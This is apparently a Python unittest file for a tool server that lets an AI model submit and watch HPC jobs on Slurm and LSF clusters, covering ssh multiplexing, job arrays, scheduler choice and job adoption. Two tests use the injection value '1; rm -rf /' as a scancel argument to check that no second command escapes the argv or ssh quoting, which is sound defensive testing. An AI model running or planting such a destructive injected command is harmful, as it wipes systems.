        # The other half: naming the local scheduler is not an ssh, so nothing is
        # refused — this one gets as far as actually running salloc.
        local_slurm(self)
        ran: list[list[str]] = []
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': ran.append(argv) or {
            "status": "ok", "stdout": "granted", "stderr": "", "returncode": 0})
        res = server_hpc.cluster_allocate(partition="cpu", confirm=True,
                                       scheduler="local")
        self.assertEqual(res["status"], "ok")
        self.assertEqual(ran[0][0], "salloc")

    def test_an_argv_is_exec_d_as_it_stands_when_slurm_is_here(self) -> None:
        # The property the submitters are written for: they take their resources as
        # arguments and build the command themselves, so no shell is involved and no
        # argument can become a second command.
        self.assertEqual(cluster_site.exec_argv(["scancel", "1; rm -rf /"]),
                         ["scancel", "1; rm -rf /"])

    def test_an_argv_keeps_its_arguments_whole_over_ssh(self) -> None:
        """The same property in the form that survives ssh.

        ``ssh`` has no argv to hand over, only a command line for the far side to
        parse — so each element is quoted on the way out, and what the remote shell
        splits is exactly the argv built here.
        """
        argv = cluster_site.exec_argv(["scancel", "1; rm -rf /"], host="host-a")
        self.assertEqual(argv[0], "ssh")
        self.assertEqual(argv[-1], shlex.quote("scancel '1; rm -rf /'"))


class SharedSshConnectionTests(unittest.TestCase):
    """MIMIR's calls to a host share one ssh connection: a master started apart from any
    call, joined once its socket answers."""

    def setUp(self) -> None:
        self.runtime = tempfile.mkdtemp()
        os.chmod(self.runtime, 0o700)
        env = patch.dict(os.environ, {"XDG_RUNTIME_DIR": self.runtime,
                                      "MIMIR_SSH_MULTIPLEX": "1"})
        env.start()
        self.addCleanup(env.stop)
        self.addCleanup(lambda: __import__("shutil").rmtree(self.runtime, True))
        started = patch.dict(ssh_mux._started, clear=True)
        started.start()
        self.addCleanup(started.stop)
        popen = patch.object(ssh_mux.subprocess, "Popen")
        self.popen = popen.start()
        self.addCleanup(popen.stop)

    def _listen(self, host: str):
        import socket
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        server.bind(ssh_mux.socket_path(host))
        server.listen(1)
        self.addCleanup(server.close)

    def test_a_call_joins_the_master_that_answers(self) -> None:
        self._listen("host-a")
        argv = cluster_site.argv_for("squeue", host="host-a")
        path = ssh_mux.socket_path("host-a")
        self.assertIn("ControlMaster=no", argv)
        self.assertIn(f"ControlPath={path}", argv)
        self.assertLess(argv.index(f"ControlPath={path}"), argv.index("--"))
        self.popen.assert_not_called()

    def test_without_a_master_the_call_goes_alone_and_one_is_started(self) -> None:
        argv = cluster_site.argv_for("squeue", host="host-a")
        self.assertFalse([a for a in argv if a.startswith("Control")])
        master, = [c.args[0] for c in self.popen.call_args_list]
        self.assertEqual(master[master.index("--") + 1], "host-a")
        for option in ("ControlMaster=yes", f"ControlPersist={ssh_mux.PERSIST}",
                       "BatchMode=yes", "-N", "-f"):
            self.assertIn(option, master)
        # Detached, no pipe of a call: a master holding a reader's stderr makes it wait.
        kwargs = self.popen.call_args.kwargs
        self.assertTrue(kwargs["start_new_session"])
        for stream in ("stdin", "stdout", "stderr"):
            self.assertEqual(kwargs[stream], ssh_mux.subprocess.DEVNULL)
        cluster_site.argv_for("squeue", host="host-a")
        self.assertEqual(self.popen.call_count, 1)

    def test_a_socket_left_by_a_dead_master_is_replaced(self) -> None:
        path = ssh_mux.socket_path("host-a")
        Path(path).write_text("")
        argv = cluster_site.argv_for("squeue", host="host-a")
        self.assertNotIn(f"ControlPath={path}", argv)
        self.assertFalse(os.path.lexists(path))
        self.assertEqual(self.popen.call_count, 1)

    def test_a_directory_others_can_enter_is_not_used(self) -> None:
        folder = os.path.join(self.runtime, "mimir-ssh")
        os.mkdir(folder, 0o755)
        os.chmod(folder, 0o755)
        argv = cluster_site.argv_for("squeue", host="host-a")
        self.assertFalse([a for a in argv if a.startswith("Control")])
        self.popen.assert_not_called()

    def test_switched_off_nothing_is_shared(self) -> None:
        self._listen("host-a")
        with patch.dict(os.environ, {"MIMIR_SSH_MULTIPLEX": "0"}):
            argv = cluster_site.argv_for("squeue", host="host-a")
        self.assertFalse([a for a in argv if a.startswith("Control")])
        self.popen.assert_not_called()

    def test_the_local_scheduler_has_no_ssh(self) -> None:
        self.assertEqual(cluster_site.argv_for("squeue"), ["bash", "-lc", "squeue"])
        self.popen.assert_not_called()


class JobArraysTests(unittest.TestCase):
    """A Slurm job array reports finished only when every element has."""

    def setUp(self) -> None:
        local_slurm(self)

    def _state(self, mapping: dict) -> tuple[str, str]:
        stub_attr(self, cluster_commands, "run_bash", _canned(mapping))
        state, raw = hpc_jobs.normalized_job_state("4101")[:2]
        return state, raw

    def test_one_task_still_running_keeps_the_array_live(self) -> None:
        state, _raw = self._state({"squeue": ("ok", "RUNNING\nRUNNING\nPENDING")})
        self.assertEqual(state, "running")

    def test_an_array_waiting_to_start_is_pending(self) -> None:
        state, _raw = self._state({"squeue": ("ok", "PENDING\nPENDING")})
        self.assertEqual(state, "pending")

    def test_a_finished_task_does_not_settle_the_whole_array(self) -> None:
        # The failure this exists for: the queue still holds live tasks, and sacct
        # already has a terminal line for the ones that are done.
        state, _raw = self._state({"squeue": ("ok", "RUNNING"),
                                   "sacct": ("ok", "COMPLETED\nCOMPLETED")})
        self.assertEqual(state, "running")

    def test_an_array_is_done_only_when_every_task_completed(self) -> None:
        state, _raw = self._state({"squeue": ("ok", ""),
                                   "sacct": ("ok", "COMPLETED\nCOMPLETED")})
        self.assertEqual(state, "done")

    def test_one_failed_task_makes_the_array_crashed(self) -> None:
        # An array where a task failed is not an array that completed, whichever line
        # happens to come first.
        state, raw = self._state({"squeue": ("ok", ""),
                                  "sacct": ("ok", "COMPLETED\nFAILED\nCOMPLETED")})
        self.assertEqual(state, "crashed")
        self.assertIn("FAILED", raw)


class ManySchedulersOneSessionTests(unittest.TestCase):
    """One conversation uses several schedulers: the destination is chosen per call (refused
    when ambiguous), and a job is found again from its id alone.
    """

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self._jobs = os.path.join(self._tmp.name, "hpc_jobs")
        env = patch.dict(os.environ, {"MIMIR_HPC_JOBS_DIR": self._jobs,
                                      "MIMIR_STATE_DIR": self._tmp.name}, clear=False)
        env.start()
        self.addCleanup(env.stop)
        stub_attr(self, hpc_jobs, "submitted_here_by_host", lambda *_a, **_k: {})
        # The inventory describes each host's hardware, so no real scheduler is asked.
        self._hardware: dict[str, str | None] = {}
        stub_attr(self, cluster_commands, "capture",
                  lambda script, timeout, *, host="": self._capture(script, host, timeout))
        cluster_reads.forget_cluster_digest()
        self.addCleanup(cluster_reads.forget_cluster_digest)

    def _capture(self, script, host, timeout):
        answer = self._hardware.get(host, _SCONTROL)
        if answer is None or not script.startswith("scontrol"):
            return None
        return answer

    def _reaching(self, *hosts: str) -> None:
        """Make the session reach exactly *hosts* ("" being this machine's own)."""
        local_slurm(self, "" in hosts)
        for host in hosts:
            if host:
                cluster_site.record_host(host)

    def _answers(self, knows: dict[str, str]) -> list[tuple[str, str]]:
        """Let only the named hosts know a job, and record who was asked.

        The asking order is the assertion that matters: the hint first, then the rest
        — a poll runs on a timer for the life of a run, so a sweep on every tick is
        not a detail.
        """
        asked: list[tuple[str, str]] = []

        def fake(script, timeout, stdin=None, *, host=""):
            asked.append((host, script.split()[0]))
            state = knows.get(host, "")
            if "squeue" in script:
                return {"status": "ok", "stdout": state, "stderr": "",
                        "returncode": 0}
            # The registration probe names the scheduler it found.
            out = "slurm\n" if script.startswith("command -v sbatch") else ""
            return {"status": "ok", "stdout": out, "stderr": "", "returncode": 0}

        stub_attr(self, cluster_commands, "run_bash", fake)
        return asked

    def test_a_submission_is_refused_rather_than_sent_somewhere_by_default(self) -> None:
        """With two schedulers reachable, a submission that names neither is refused, not sent
        to the first.
        """
        self._reaching("", "host-b")
        res = server_hpc.cluster_submit(command="echo hi", partition="cpu",
                                       confirm=True)
        self.assertEqual(res["status"], "error")
        self.assertIn("local", res["error"])
        self.assertIn("host-b", res["error"])
        self.assertIn("scheduler=", res["error"])

    def test_one_scheduler_needs_no_naming(self) -> None:
        # The ordinary site: nothing to choose between, so nothing to say.
        self._reaching("")
        self._answers({})
        res = server_hpc.cluster_submit(command="echo hi", partition="cpu",
                                       confirm=True, work_dir=self._tmp.name)
        self.assertEqual(res["status"], "error")  # the fake sbatch prints no id
        self.assertNotIn("scheduler=", res.get("error", ""))

    def test_a_job_is_found_on_the_scheduler_that_knows_it(self) -> None:
        """An id alone is enough, which is what the wake needs.

        A watcher re-armed after a window reload polls cluster_job_status(job_id) with
        no host — it has none to pass. So the answer has to be found: the descriptor's
        record first, and failing that every reachable scheduler.
        """
        self._reaching("", "host-b")
        asked = self._answers({"host-b": "RUNNING"})
        res = server_hpc.cluster_job_status(job_id="7001")
        self.assertEqual(res["state"], "running")
        self.assertEqual(res["scheduler"], "host-b")
        # In inventory order, and each host asked out before the next is tried: a
        # scheduler that does not know the id answers squeue and then sacct.
        self.assertEqual(list(dict.fromkeys(host for host, _ in asked)),
                         ["", "host-b"])

    def test_what_the_sweep_found_is_written_down_for_the_next_poll(self) -> None:
        # Polls run on a timer for the life of a run, so the sweep must be paid once.
        self._reaching("", "host-b")
        adopt = self._answers({"host-b": "RUNNING"})
        watched = server_hpc.cluster_watch(job_id="7001")
        self.assertEqual(watched["scheduler"], "host-b")
        with open(os.path.join(watched["job_dir"], "slurm_host")) as fh:
            self.assertEqual(fh.read().strip(), "host-b")
        asked = self._answers({"host-b": "RUNNING"})
        server_hpc.cluster_job_status(job_id="7001")
        self.assertEqual({host for host, _ in asked}, {"host-b"},
                         "the recorded host is a cache, and a poll that has one does "
                         "not sweep")
        self.assertTrue(adopt)

    def test_the_watcher_handle_stays_poll_able_by_id_alone(self) -> None:
        """The contract the client depends on, and the reason it needs no change.

        The watcher treats the descriptor as opaque and re-arms from disk with
        ``{"job_id": id}``. A handle carrying a host would be a handle the re-arm
        cannot rebuild.
        """
        self._reaching("", "host-b")
        self._answers({"host-b": "RUNNING"})
        res = server_hpc.cluster_watch(job_id="7001")
        self.assertEqual(res["background_jobs"][0]["status_op"],
                         {"tool": "cluster_job_status", "args": {"job_id": "7001"}})

    def test_a_job_no_scheduler_knows_is_refused_naming_the_ones_asked(self) -> None:
        self._reaching("", "host-b")
        self._answers({})
        res = server_hpc.cluster_watch(job_id="7001")
        self.assertEqual(res["status"], "error")
        self.assertIn("host-b", res["error"])
        self.assertIn("local", res["error"])

    def test_the_inventory_lists_what_can_be_submitted_to(self) -> None:
        self._reaching("", "host-b")
        res = server_hpc.cluster_schedulers()
        self.assertEqual([entry["scheduler"] for entry in res["schedulers"]],
                         ["local", "host-b"])
        self.assertEqual([entry["local"] for entry in res["schedulers"]],
                         [True, False])
        self.assertIn("names its scheduler", res["note"])

    def test_each_entry_says_what_its_machines_are(self) -> None:
        """Half the choice is hardware, and it has to be here to be made here.

        A model that must spend a cluster_nodes call per candidate before it can pick
        one picks without looking.
        """
        self._reaching("", "host-b")
        entries = server_hpc.cluster_schedulers()["schedulers"]
        self.assertIn("node type", entries[0]["hardware"])
        self.assertIn("x86_64", entries[0]["hardware"])
        self.assertEqual(len(entries[1]["node_types"]), 2)

    def test_a_silent_host_is_listed_without_being_called_empty(self) -> None:
        """Unknown hardware is not absent hardware, and neither is an error."""
        self._hardware["host-b"] = None
        self._reaching("", "host-b")
        entries = server_hpc.cluster_schedulers()["schedulers"]
        self.assertIn("node type", entries[0]["hardware"])
        self.assertEqual(entries[1]["hardware"], "")
        self.assertIn("unknown, not absent", entries[1]["hardware_note"])

    def test_a_host_is_verified_before_it_is_added(self) -> None:
        # Nothing is recorded on a guess: an unreachable host in the inventory is a
        # destination that swallows submissions.
        self._reaching("")
        stub_attr(self, cluster_commands, "run_bash", lambda script, t, stdin=None, host="": {
            "status": "error", "stderr": "ssh: Could not resolve hostname",
            "returncode": 255})
        res = server_hpc.cluster_schedulers(add="unreachable-host")
        self.assertEqual(res["status"], "error")
        self.assertNotIn("unreachable-host", cluster_site.hosts())

    def test_a_host_that_answers_is_added_and_can_be_dropped(self) -> None:
        self._reaching("")
        self._answers({})
        added = server_hpc.cluster_schedulers(add="host-b")
        self.assertIn("host-b", cluster_site.hosts())
        self.assertIn("added", added["added"]["note"])
        dropped = server_hpc.cluster_schedulers(forget="host-b")
        self.assertNotIn("host-b", cluster_site.hosts())
        self.assertIn("dropped", dropped["dropped"]["note"])

    def test_an_lsf_host_is_added_as_lsf(self) -> None:
        """The probe says which scheduler answers, and the registry keeps it."""
        self._reaching("")
        stub_attr(self, cluster_commands, "run_bash", lambda script, timeout, stdin=None, *, host="": {
            "status": "ok", "stdout": "lsf\n", "stderr": "", "returncode": 0})
        added = server_hpc.cluster_schedulers(add="lsf-login")
        self.assertEqual(added["added"]["kind"], "lsf")
        self.assertEqual(cluster_site.kind_of("lsf-login"), "lsf")
        self.assertIn("bsub answers", added["added"]["note"])

    def test_the_local_scheduler_is_not_a_record_to_drop(self) -> None:
        self._reaching("")
        res = server_hpc.cluster_schedulers(forget="local")
        self.assertIn("not a record", res["dropped"]["note"])
        self.assertEqual(cluster_site.hosts(), [""])


class SubmittedHereTests(unittest.TestCase):
    """Which of the user's queued jobs a command of this session submitted."""

    def test_only_the_submissions_in_a_command_of_this_session(self) -> None:
        stub_attr(self, cluster_site, "queued_submissions",
                  lambda *_a, **_k: {"4101": 1000.0, "7700": 10.0})
        stub_attr(self, shell_activity, "submitted_by_this_session", lambda t: t > 500)
        self.assertEqual(cluster_site.submitted_here(host=""), ["4101"])

    def test_a_scheduler_that_did_not_answer_is_unknown_not_empty(self) -> None:
        stub_attr(self, cluster_site, "queued_submissions", lambda *_a, **_k: None)
        self.assertIsNone(cluster_site.submitted_here(host=""))


class TheQueueSaysWhatIsWatchedTests(unittest.TestCase):
    """The queue says per row whether a descriptor covers the job, and hands the unwatched set
    to the client.
    """

    def setUp(self) -> None:
        local_slurm(self)
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self._jobs = os.path.join(self._tmp.name, "hpc_jobs")
        env = patch.dict(os.environ, {"MIMIR_HPC_JOBS_DIR": self._jobs,
                                      "MIMIR_STATE_DIR": self._tmp.name}, clear=False)
        env.start()
        self.addCleanup(env.stop)


    def _recorded(self, job_id: str, host: str | None = "") -> None:
        """A descriptor as a submission or an adoption leaves it.

        *host* None is the one written before the scheduler was recorded beside the
        id, which still has to vouch for its job: an old submission reported as
        unwatched work is a reminder that cannot be acted on.
        """
        job_dir = os.path.join(self._jobs, f"20261010T120000Z-{job_id[-4:]}")
        os.makedirs(job_dir, exist_ok=True)
        with open(os.path.join(job_dir, "slurm_job_id"), "w") as fh:
            fh.write(job_id)
        if host is not None:
            with open(os.path.join(job_dir, "slurm_host"), "w") as fh:
                fh.write(host)

    def _queue(self, *rows: str, scheduler: str = "", mine: list[str] | None = None) -> dict:
        """The queue answering *rows*; *mine* the ids this session submitted (all, unsaid)."""
        stub_attr(self, cluster_commands, "run_bash", _canned({"squeue": ("ok", "\n".join(rows))}))
        ids = [row.split("|", 1)[0] for row in rows] if mine is None else mine
        stub_attr(self, cluster_site, "submitted_here", lambda *_a, **_k: ids)
        return server_hpc.cluster_queue(scheduler=scheduler)

    def test_a_job_this_session_did_not_submit_is_not_its_to_adopt(self) -> None:
        # Another project's campaign, running for hours under the same user: listed,
        # not watched, and no reminder asks this session to adopt it.
        res = self._queue("7700|me|RUNNING|18:02:11|24:00:00|1|node7|sweep", mine=[])
        self.assertEqual(res["jobs"][0]["watched"], False)
        self.assertNotIn("unwatched", res)

    def test_a_job_with_no_descriptor_is_reported_unwatched(self) -> None:
        res = self._queue("4100|me|RUNNING|0:23|1:00:00|1|node1|smoke,rom")
        self.assertEqual(res["jobs"][0]["watched"], False)
        self.assertEqual(res["unwatched"], ["4100"])
        self.assertIn("cluster_watch", res["unwatched_hint"])

    def test_a_recorded_job_is_not_in_the_set(self) -> None:
        self._recorded("4100")
        res = self._queue("4100|me|RUNNING|0:23|1:00:00|1|node1|smoke,rom")
        self.assertEqual(res["jobs"][0]["watched"], True)
        self.assertNotIn("unwatched", res)

    def test_the_same_id_on_another_scheduler_is_a_different_job(self) -> None:
        """A job is identified by scheduler and id: the same id on another cluster is another job."""
        self._recorded("4100", host="")        # on this machine's own scheduler
        res = self._queue("4100|me|RUNNING|0:23|1:00:00|1|node1|someone-elses-sweep",
                          scheduler="host-b")
        self.assertEqual(res["jobs"][0]["watched"], False)
        self.assertEqual(res["unwatched"], ["4100"])
        self.assertEqual(res["scheduler"], "host-b")

    def test_a_descriptor_that_did_not_record_a_host_still_covers_its_job(self) -> None:
        # Written before the host was kept beside the id. It cannot say where its job
        # is, and must not therefore be read as watching nothing.
        self._recorded("4100", host=None)
        res = self._queue("4100|me|RUNNING|0:23|1:00:00|1|node1|rom",
                          scheduler="host-b")
        self.assertEqual(res["jobs"][0]["watched"], True)
        self.assertNotIn("unwatched", res)

    def test_an_array_is_covered_by_its_base_id(self) -> None:
        # The id on disk is rarely the id in a row: an array is adopted or submitted
        # under its base and the queue then lists its tasks. Read literally, every task
        # of a watched array reads as unwatched and the nudge fires on all eight.
        self._recorded("4101")
        res = self._queue(
            "4101_1|me|RUNNING|0:11|1:00:00|4|node2|smoke,rom,C",
            "4101_[2-8]|me|PENDING|0:00|1:00:00|4|(Dependency)|smoke,rom,C")
        self.assertEqual([row["watched"] for row in res["jobs"]], [True, True])
        self.assertNotIn("unwatched", res)

    def test_the_watched_and_the_unwatched_are_told_apart(self) -> None:
        self._recorded("4100")
        res = self._queue(
            "4100|me|RUNNING|0:23|1:00:00|1|node1|server",
            "4101_3|me|RUNNING|0:11|1:00:00|4|node2|client")
        # Named by array, not by task: adoption is by array, so the answer says what
        # there is to hand over rather than how many rows it occupies.
        self.assertEqual(res["unwatched"], ["4101"])

    def test_an_unwatched_array_is_one_thing_to_hand_over(self) -> None:
        # Eight task rows are one descriptor to write. Listed one by one, the reminder
        # built on this asks for eight calls that all land on "already recorded".
        res = self._queue(
            *[f"4101_{n}|me|RUNNING|0:11|1:00:00|4|node2|client" for n in range(1, 9)])
        self.assertEqual(res["unwatched"], ["4101"])
        self.assertEqual([row["watched"] for row in res["jobs"]], [False] * 8,
                         "the per-row flag still answers for the row")


class SlurmWatchTests(unittest.TestCase):
    """Adopting a job this server did not submit — the one it could never see.

    Their real submissions go through a site launcher inside a shell call, which prints
    the ids and exits. Nothing of MIMIR's is involved, so nothing is tracked: the job
    runs all night, no wake is owed, and the process stops on its idle TTL.
    """

    def setUp(self) -> None:
        # What else of the user's is running is asked through the shared seam, not
        # through this module's _run_bash — so it is stubbed separately or every case
        # here shells out to a real scheduler and waits out its timeout.
        stub_attr(self, hpc_jobs, "submitted_here_by_host", lambda *_a, **_k: {"": []})
        # One scheduler, this machine's own, so resolution has nothing to refuse and
        # the real cluster_site.resolve_host is what runs. Forced rather than mocked: the
        # probe is a fact about the developer's machine, which a test may not inherit.
        local_slurm(self)
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self._jobs = os.path.join(self._tmp.name, "hpc_jobs")
        env = patch.dict(os.environ, {"MIMIR_HPC_JOBS_DIR": self._jobs}, clear=False)
        env.start()
        self.addCleanup(env.stop)


    def _watch(self, mapping: dict, job_id: str = "4100", **kwargs) -> dict:
        stub_attr(self, cluster_commands, "run_bash", _canned(mapping))
        return server_hpc.cluster_watch(job_id=job_id, **kwargs)

    def test_a_running_job_is_recorded_and_watched(self) -> None:
        res = self._watch({"squeue": ("ok", "RUNNING")}, note="smoke ROM")
        self.assertEqual(res["status"], "ok")
        self.assertEqual(res["state"], "running")
        # The descriptor the scan reads, which is the whole point of the tool.
        with open(os.path.join(res["job_dir"], "slurm_job_id")) as fh:
            self.assertEqual(fh.read().strip(), "4100")
        # And the handle the client watcher arms on, in the shape cluster_submit's has
        # but under the plural key: this call launched nothing, it handed a run over,
        # and the singular key is only ever read from a tool that declares a launch.
        self.assertEqual(res["background_jobs"][0]["job_key"], "4100")
        self.assertEqual(res["background_jobs"][0]["status_op"]["tool"],
                         "cluster_job_status")
        self.assertNotIn("background_job", res)

    def test_an_array_base_id_is_accepted(self) -> None:
        res = self._watch({"squeue": ("ok", "RUNNING\nPENDING")}, job_id="4101")
        self.assertEqual(res["state"], "running")

    def test_one_array_task_is_accepted(self) -> None:
        res = self._watch({"squeue": ("ok", "RUNNING")}, job_id="4101_3")
        self.assertEqual(res["status"], "ok")

    def test_a_job_slurm_never_heard_of_is_refused(self) -> None:
        # A descriptor for a job that does not exist is worse than none: it holds the
        # process open until the staleness horizon for a run nobody is waiting on.
        res = self._watch({"squeue": ("ok", ""), "sacct": ("ok", "")})
        self.assertEqual(res["status"], "error")
        self.assertFalse(os.path.isdir(self._jobs), "it wrote a descriptor anyway")

    def test_a_job_name_is_not_a_job_id(self) -> None:
        res = self._watch({"squeue": ("ok", "RUNNING")}, job_id="smoke,rom,morTL")
        self.assertEqual(res["status"], "error")

    def test_a_finished_job_is_recorded_without_a_watcher(self) -> None:
        # A watcher put on a finished job reports it at its first poll, which is a
        # wake for news the caller is already holding.
        res = self._watch({"squeue": ("ok", ""), "sacct": ("ok", "COMPLETED")})
        self.assertEqual(res["state"], "done")
        self.assertNotIn("background_jobs", res)
        with open(os.path.join(res["job_dir"], "slurm_state")) as fh:
            self.assertEqual(fh.read().strip(), "done")

    def test_adopting_twice_does_not_make_a_second_descriptor(self) -> None:
        first = self._watch({"squeue": ("ok", "RUNNING")})
        again = self._watch({"squeue": ("ok", "RUNNING")})
        self.assertEqual(again["job_dir"], first["job_dir"])
        self.assertEqual(len(os.listdir(self._jobs)), 1)

    def _refuse_slurm(self):
        """A _run_bash that fails the test if anything asks a scheduler."""
        def fake(*_a, **_k):
            self.fail("it asked a scheduler for something the directory already knows")
        stub_attr(self, cluster_commands, "run_bash", fake)

    def test_a_job_already_recorded_is_handed_over_again(self) -> None:
        """Watching a job already recorded hands its descriptor over again, since its watcher
        may be gone.
        """
        self._watch({"squeue": ("ok", "RUNNING")})
        self._refuse_slurm()          # the disk settles this, not two ssh round trips
        again = server_hpc.cluster_watch(job_id="4100")
        self.assertEqual(again["status"], "ok")
        self.assertEqual(again["background_jobs"][0]["job_key"], "4100")
        self.assertEqual(again["recorded_by"], "this conversation")

    def test_a_job_already_recorded_as_over_is_not_handed_over(self) -> None:
        # Its end was recorded by the poll that saw it, and a watcher put on it now
        # would report at its first poll — a wake for news already delivered.
        res = self._watch({"squeue": ("ok", ""), "sacct": ("ok", "COMPLETED")})
        self.assertEqual(res["state"], "done")
        self._refuse_slurm()
        again = server_hpc.cluster_watch(job_id="4100")
        self.assertEqual(again["state"], "done")
        self.assertNotIn("background_jobs", again)

    def test_the_headline_promises_no_resume_of_its_own(self) -> None:
        # Whether anything watches the job is the client's to say, and it says so when
        # it registers a watcher. A server that guarantees a resume it does not perform
        # produces a model that ends its turn on a promise nobody is holding — which is
        # what every front-end with no watcher hook was handed here.
        res = self._watch({"squeue": ("ok", "PENDING")})
        self.assertNotIn("resumed", res["headline"])
        self.assertIn("4100", res["headline"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
